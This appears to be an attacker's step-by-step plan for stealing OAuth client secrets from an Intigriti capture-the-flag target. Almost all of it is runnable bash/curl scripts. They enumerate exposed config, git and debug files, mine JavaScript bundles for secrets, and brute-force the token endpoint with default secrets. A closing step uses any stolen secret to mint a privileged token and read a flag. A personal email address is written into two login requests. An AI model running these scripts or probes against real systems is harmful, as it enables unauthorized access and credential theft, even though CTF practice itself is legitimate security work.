# Pass 64 — Client Secret Extraction

## The one goal

Get the `client_secret` for any BFF client (`bff-init`, `bff-company`,
`bff-researcher`, `bff-support`, `bff-reward-system`). With it we hit the
token endpoint at `login.pwn.intigriti.rocks/connect/token` directly, get a
token with `company_api` scope, and read the flag submission.

## What we already know

- IdP: `login.pwn.intigriti.rocks`
- Discovery: `/.well-known/openid-configuration` (full doc retrieved)
- Token endpoint: `/connect/token`
- BFF: `app.pwn.intigriti.rocks` (ASP.NET, Duende BFF v4, YARP proxy)
- Known clients: `bff-init`, `bff-researcher`, `bff-company`, `bff-support`, `bff-reward-system`
- All grant types require client_secret (confidential clients)
- Company API at `api.pwn.intigriti.rocks/external/company/v1/submissions/FLAGPROJECT-MSH5B19R` returns 401 (exists, needs company token)
- Session cookie: `__Host-Intigriti.Web.Researcher`
- CSRF cookie: `__Host-Intigriti.CsrfToken.Researcher`

## Constraints

- Rate: ~1 req/2.5s (use 3s delays)
- `X-Intigriti-Username: treyky` header required
- Valid session cookie required for authenticated endpoints
- Cookie name: `__Host-Intigriti.Web.Researcher` (set it from browser)

---

## TRACK 1: ASP.NET Configuration Endpoints

ASP.NET SPA templates expose `/_configuration/{clientId}` which returns
client parameters. Misconfigured instances include the secret.

```bash
BASE="https://app.pwn.intigriti.rocks"
COOKIE="__Host-Intigriti.Web.Researcher=<YOUR_COOKIE>"
HDR="X-Intigriti-Username: treyky"

# ASP.NET SPA config endpoint — might return client_secret
for CLIENT in bff-init bff-researcher bff-company bff-support bff-reward-system; do
  echo "=== _configuration/$CLIENT ==="
  curl -s -H "$HDR" -b "$COOKIE" "$BASE/_configuration/$CLIENT" | head -c 2000
  echo
  sleep 3
done

# Also try at the IdP
IDP="https://login.pwn.intigriti.rocks"
for CLIENT in bff-init bff-researcher bff-company bff-support bff-reward-system; do
  echo "=== IdP _configuration/$CLIENT ==="
  curl -s -H "$HDR" "$IDP/_configuration/$CLIENT" | head -c 2000
  echo
  sleep 3
done
```

---

## TRACK 2: BFF Diagnostics Endpoint

Duende BFF exposes `/bff/diagnostics`. This has NEVER been called with
proper headers. It might reveal session tokens, client config, or scopes.

```bash
BASE="https://app.pwn.intigriti.rocks"
COOKIE="__Host-Intigriti.Web.Researcher=<YOUR_COOKIE>"

# /bff/diagnostics with X-CSRF:1 (REQUIRED for BFF management endpoints)
echo "=== /bff/diagnostics ==="
curl -sv -H "X-CSRF: 1" -H "X-Intigriti-Username: treyky" -b "$COOKIE" \
  "$BASE/bff/diagnostics" 2>&1 | head -c 3000
sleep 3

# /bff/user with X-CSRF:1 — get full claims
echo "=== /bff/user ==="
curl -sv -H "X-CSRF: 1" -H "X-Intigriti-Username: treyky" -b "$COOKIE" \
  "$BASE/bff/user" 2>&1 | head -c 3000
sleep 3

# /bff/backchannel — back-channel logout, might leak info
echo "=== /bff/backchannel GET ==="
curl -sv -H "X-CSRF: 1" -H "X-Intigriti-Username: treyky" -b "$COOKIE" \
  "$BASE/bff/backchannel" 2>&1 | head -c 2000
sleep 3

echo "=== /bff/backchannel POST ==="
curl -sv -X POST -H "X-CSRF: 1" -H "X-Intigriti-Username: treyky" -b "$COOKIE" \
  "$BASE/bff/backchannel" 2>&1 | head -c 2000
```

---

## TRACK 3: Server-Side Config File Exposure

ASP.NET stores secrets in config files. If the web server serves them:

```bash
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

CONFIG_PATHS=(
  # ASP.NET config files
  "/appsettings.json"
  "/appsettings.development.json"
  "/appsettings.Development.json"
  "/appsettings.production.json"
  "/appsettings.Production.json"
  "/appsettings.staging.json"
  "/web.config"
  "/Web.config"

  # .NET publish artifacts
  "/.publish/appsettings.json"
  "/bin/appsettings.json"
  "/bin/Debug/appsettings.json"
  "/bin/Release/appsettings.json"

  # Docker / container config
  "/docker-compose.yml"
  "/docker-compose.yaml"
  "/Dockerfile"
  "/.env"
  "/.env.production"
  "/.env.local"

  # Kubernetes / infrastructure
  "/k8s/deployment.yaml"
  "/manifest.json"

  # Backup files
  "/appsettings.json.bak"
  "/appsettings.json.old"
  "/appsettings.json.orig"
  "/appsettings.json~"
  "/web.config.bak"
  "/web.config.old"

  # User secrets reference
  "/secrets.json"
  "/.secrets"
  "/config.json"
  "/configuration.json"
)

for P in "${CONFIG_PATHS[@]}"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "$HDR" "$BASE$P")
  if [ "$STATUS" != "404" ] && [ "$STATUS" != "403" ]; then
    echo "[HIT $STATUS] $P"
    curl -s -H "$HDR" "$BASE$P" | head -c 2000
    echo
  fi
  sleep 2
done

# Same on the IdP
IDP="https://login.pwn.intigriti.rocks"
for P in "/appsettings.json" "/appsettings.development.json" "/appsettings.Development.json" \
         "/web.config" "/.env" "/secrets.json" "/config.json"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "$HDR" "$IDP$P")
  if [ "$STATUS" != "404" ] && [ "$STATUS" != "403" ]; then
    echo "[HIT $STATUS] IdP $P"
    curl -s -H "$HDR" "$IDP$P" | head -c 2000
    echo
  fi
  sleep 2
done

# Same on the API server
API="https://api.pwn.intigriti.rocks"
for P in "/appsettings.json" "/appsettings.development.json" "/appsettings.Development.json" \
         "/web.config" "/.env" "/secrets.json" "/config.json"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "$HDR" "$API$P")
  if [ "$STATUS" != "404" ] && [ "$STATUS" != "403" ]; then
    echo "[HIT $STATUS] API $P"
    curl -s -H "$HDR" "$API$P" | head -c 2000
    echo
  fi
  sleep 2
done
```

**IMPORTANT:** Any 200 response — check content-type first. If `text/html`,
it's SPA fallback (ignore). If `application/json` or `application/xml` or
`text/plain`, read the body carefully.

---

## TRACK 4: Source Maps

If `.js.map` files are served, they contain the original server-side source.
BFF configuration with client_secret might be in there.

```bash
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

# Main SPA bundle map
curl -s -o /dev/null -w "%{http_code}" -H "$HDR" \
  "$BASE/researcher/main-CZTOCV6E.js.map"
echo " main.js.map"
sleep 3

# Try common server-side bundle paths
for P in \
  "/app.bundle.js.map" \
  "/vendor.bundle.js.map" \
  "/runtime.js.map" \
  "/server.js.map" \
  "/server/main.js.map" \
  "/_framework/blazor.server.js.map" \
  "/js/site.js.map" \
  ; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "$HDR" "$BASE$P")
  [ "$STATUS" != "404" ] && [ "$STATUS" != "403" ] && echo "[HIT $STATUS] $P"
  sleep 2
done

# IdP source maps
IDP="https://login.pwn.intigriti.rocks"
for P in "/app.bundle.js.map" "/js/site.js.map" "/dist/main.js.map"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "$HDR" "$IDP$P")
  [ "$STATUS" != "404" ] && [ "$STATUS" != "403" ] && echo "[HIT $STATUS] IdP $P"
  sleep 2
done
```

---

## TRACK 5: Git Exposure

If `.git/` is accessible, we can reconstruct the entire codebase.

```bash
BASE="https://app.pwn.intigriti.rocks"
IDP="https://login.pwn.intigriti.rocks"
API="https://api.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

for HOST in "$BASE" "$IDP" "$API"; do
  for P in "/.git/HEAD" "/.git/config" "/.git/index" "/.gitignore"; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "$HDR" "$HOST$P")
    if [ "$STATUS" != "404" ] && [ "$STATUS" != "403" ]; then
      echo "[HIT $STATUS] $HOST$P"
      curl -s -H "$HDR" "$HOST$P" | head -c 500
      echo
    fi
    sleep 2
  done
done
```

---

## TRACK 6: Token Endpoint Error Mining

Malformed requests to the token endpoint might leak configuration in
verbose error messages.

```bash
IDP="https://login.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

# 1. Known client with wrong secret — does the error say anything useful?
echo "=== wrong secret ==="
curl -sv -X POST "$IDP/connect/token" \
  -H "$HDR" \
  -d "grant_type=client_credentials&client_id=bff-init&client_secret=wrong" \
  2>&1 | head -c 2000
sleep 3

# 2. Try each client_id with common default secrets
for CLIENT in bff-init bff-company bff-researcher bff-support bff-reward-system; do
  for SECRET in "secret" "Secret" "$CLIENT" "${CLIENT}-secret" "password" "Password1!" \
    "changeit" "changeme" "default" "test" "dev" "development" \
    "49C1A7E1-0C79-4A89-A3D6-A37998FB86B0" "intigriti" "Intigriti" \
    "intigriti-secret" "pwn" "captureourflag" "ctf" "flagproject"; do
    RESP=$(curl -s -X POST "$IDP/connect/token" \
      -H "$HDR" \
      -d "grant_type=client_credentials&client_id=$CLIENT&client_secret=$SECRET")
    # If NOT "invalid_client", we might have the right secret
    if ! echo "$RESP" | grep -q "invalid_client"; then
      echo "[INTERESTING] $CLIENT / $SECRET → $RESP"
    fi
    sleep 2
  done
done

# 3. Client credentials with company scope
echo "=== client_credentials with scopes ==="
for CLIENT in bff-init bff-company; do
  curl -sv -X POST "$IDP/connect/token" \
    -H "$HDR" \
    -d "grant_type=client_credentials&client_id=$CLIENT&client_secret=test&scope=company_api" \
    2>&1 | tail -20
  sleep 3
done

# 4. Password grant (IdP supports it)
echo "=== password grant ==="
curl -sv -X POST "$IDP/connect/token" \
  -H "$HDR" \
  -d "grant_type=password&client_id=bff-init&client_secret=test&username=ogunlanadayo01187@gmail.com&password=test&scope=openid" \
  2>&1 | tail -20
sleep 3

# 5. Device code flow — might have weaker client auth
echo "=== device_authorization ==="
curl -sv -X POST "$IDP/connect/deviceauthorization" \
  -H "$HDR" \
  -d "client_id=bff-company&scope=company_api openid" \
  2>&1 | tail -20
sleep 3

# 6. CIBA flow
echo "=== CIBA ==="
curl -sv -X POST "$IDP/connect/ciba" \
  -H "$HDR" \
  -d "client_id=bff-company&scope=company_api&login_hint=ogunlanadayo01187@gmail.com" \
  2>&1 | tail -20
```

---

## TRACK 7: Swagger & API Documentation

The company swagger returned 302 in pass 37. Follow it.

```bash
API="https://api.pwn.intigriti.rocks"
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

# Company API swagger (302 last time — follow redirects)
echo "=== Company Swagger ==="
curl -svL -H "$HDR" "$API/external/company/swagger" 2>&1 | head -c 5000
sleep 3

# Swagger JSON paths
for P in \
  "/external/company/swagger/v1/swagger.json" \
  "/external/company/swagger/v2/swagger.json" \
  "/external/company/swagger.json" \
  "/external/company/v1/swagger.json" \
  "/external/company/openapi.json" \
  "/external/company/api-docs" \
  "/external/researcher/swagger/v1/swagger.json" \
  "/external/researcher/swagger.json" \
  "/swagger/v1/swagger.json" \
  "/swagger.json" \
  "/openapi.json" \
  "/api-docs" \
  "/.well-known/openapi" \
  ; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "$HDR" "$API$P")
  if [ "$STATUS" != "404" ] && [ "$STATUS" != "403" ]; then
    echo "[HIT $STATUS] API $P"
    curl -s -H "$HDR" "$API$P" | head -c 3000
    echo
  fi
  sleep 2
done

# BFF swagger
for P in "/swagger/v1/swagger.json" "/swagger.json" "/openapi.json" "/api-docs"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "$HDR" "$BASE$P")
  if [ "$STATUS" != "404" ] && [ "$STATUS" != "403" ]; then
    echo "[HIT $STATUS] BFF $P"
    curl -s -H "$HDR" "$BASE$P" | head -c 3000
    echo
  fi
  sleep 2
done

# IdP swagger
for P in "/swagger/v1/swagger.json" "/swagger.json" "/.well-known/openapi" "/api-docs"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "$HDR" "$IDP$P")
  if [ "$STATUS" != "404" ] && [ "$STATUS" != "403" ]; then
    echo "[HIT $STATUS] IdP $P"
    curl -s -H "$HDR" "$IDP$P" | head -c 3000
    echo
  fi
  sleep 2
done
```

---

## TRACK 8: Debug / Health / Actuator Endpoints

ASP.NET and common frameworks expose diagnostics.

```bash
BASE="https://app.pwn.intigriti.rocks"
IDP="https://login.pwn.intigriti.rocks"
API="https://api.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

DEBUG_PATHS=(
  "/health"
  "/healthz"
  "/healthcheck"
  "/ready"
  "/readyz"
  "/info"
  "/status"
  "/metrics"
  "/prometheus"
  "/debug"
  "/debug/vars"
  "/diagnostics"
  "/env"
  "/actuator"
  "/actuator/env"
  "/actuator/configprops"
  "/actuator/health"
  "/manage"
  "/manage/env"
  "/_debug"
  "/_status"
  "/_health"
  "/__debug"
  "/elmah.axd"
  "/trace.axd"
  "/glimpse.axd"
  "/_blazor"
  "/_framework"
  "/error"
  "/Error"
)

for HOST in "$BASE" "$IDP" "$API"; do
  HOSTNAME=$(echo "$HOST" | sed 's|https://||')
  for P in "${DEBUG_PATHS[@]}"; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "$HDR" "$HOST$P")
    if [ "$STATUS" != "404" ] && [ "$STATUS" != "403" ] && [ "$STATUS" != "000" ]; then
      CT=$(curl -s -D- -o /dev/null -H "$HDR" "$HOST$P" 2>/dev/null | grep -i content-type | head -1)
      # Skip SPA fallback (text/html on non-IdP)
      if echo "$CT" | grep -qi "json\|xml\|plain\|octet"; then
        echo "[HIT $STATUS] $HOSTNAME$P ($CT)"
        curl -s -H "$HDR" "$HOST$P" | head -c 2000
        echo
      elif [ "$HOST" = "$IDP" ] || [ "$HOST" = "$API" ]; then
        echo "[HIT $STATUS] $HOSTNAME$P ($CT)"
        curl -s -H "$HDR" "$HOST$P" | head -c 1000
        echo
      fi
    fi
    sleep 1
  done
done
```

---

## TRACK 9: SPA Chunk Files Deep Dive

The main bundle references lazy-loaded chunks. Any of them could contain
hardcoded secrets, internal API URLs, or admin endpoints.

```bash
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

# First, get the list of chunk files from the main bundle
# Look for chunk filenames in main.js
curl -s -H "$HDR" "$BASE/researcher/main-CZTOCV6E.js" | \
  grep -oP 'chunk-[A-Z0-9]+\.js|[0-9]+-[A-Z0-9]+\.js|lazy-[A-Z0-9]+\.js' | \
  sort -u > /tmp/chunks.txt

echo "Found chunks:"
cat /tmp/chunks.txt

# Download and search each chunk for secrets
while read CHUNK; do
  echo "=== $CHUNK ==="
  curl -s -H "$HDR" "$BASE/researcher/$CHUNK" | \
    grep -oiP '(client.?secret|secret.?key|api.?key|password|token|bearer|authorization)["\s:=]+["\x27][^"\x27]{8,}["\x27]' | \
    head -5
  sleep 2
done < /tmp/chunks.txt
```

Also search the main bundle itself more carefully:

```bash
# Search for any secret-like patterns in main bundle
curl -s -H "$HDR" "$BASE/researcher/main-CZTOCV6E.js" | \
  grep -oiP '(client.?secret|clientSecret|client_secret)["\s:=]+["\x27][^"\x27]+["\x27]'

# Search for Base64-encoded config blocks (might be embedded secrets)
curl -s -H "$HDR" "$BASE/researcher/main-CZTOCV6E.js" | \
  grep -oP 'eyJ[A-Za-z0-9_-]{50,}' | while read B64; do
    echo "=== Base64 block ==="
    echo "$B64" | base64 -d 2>/dev/null | head -c 500
    echo
done

# Search for any reference to all five client IDs
curl -s -H "$HDR" "$BASE/researcher/main-CZTOCV6E.js" | \
  grep -oP '.{0,80}(bff-init|bff-company|bff-researcher|bff-support|bff-reward).{0,80}'
```

---

## TRACK 10: Company/Support Portal Config Files

All portals serve the same SPA, but they might have DIFFERENT env.json
with secrets or internal URLs.

```bash
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

# Each portal has its own assets directory
for PORTAL in researcher company support triage admin dashboard developer bot; do
  echo "=== $PORTAL env.json ==="
  curl -s -H "$HDR" "$BASE/$PORTAL/assets/config/env.json" | head -c 2000
  echo
  sleep 2

  # Also try shell.html for any portal-specific config
  echo "=== $PORTAL shell.html (config block) ==="
  curl -s -H "$HDR" "$BASE/$PORTAL/shell.html" | \
    grep -oP 'env_state\s*=\s*\{[^}]+\}' | head -c 1000
  echo
  sleep 2
done
```

---

## EXECUTION ORDER

Run tracks in this order (highest probability first):

1. **Track 2** — BFF diagnostics (never tested with proper headers)
2. **Track 1** — `/_configuration/{clientId}` (direct secret disclosure)
3. **Track 10** — Portal config files (different env.json per portal)
4. **Track 6** — Token endpoint error mining (brute common secrets)
5. **Track 7** — Swagger docs (company swagger had a 302)
6. **Track 3** — Server config files (appsettings.json etc.)
7. **Track 5** — Git exposure
8. **Track 8** — Debug/health endpoints
9. **Track 4** — Source maps
10. **Track 9** — SPA chunk deep dive

## What counts as a win

Any of these:
- The literal client_secret string for any BFF client
- An access token or refresh token with company_api scope
- A PAT (Personal Access Token) for a company account
- An API key that authenticates to the company external API
- Server source code containing the client configuration
- A debug/diagnostics response that includes session tokens

## After getting the secret

Once you have a client_secret for any client, immediately:

```bash
# Get a company-scoped token
curl -X POST "https://login.pwn.intigriti.rocks/connect/token" \
  -H "X-Intigriti-Username: treyky" \
  -d "grant_type=client_credentials&client_id=<CLIENT_ID>&client_secret=<SECRET>&scope=company_api"

# Read the flag submission
curl -H "Authorization: Bearer <TOKEN>" \
  -H "X-Intigriti-Username: treyky" \
  "https://api.pwn.intigriti.rocks/external/company/v1/submissions/FLAGPROJECT-MSH5B19R"
```
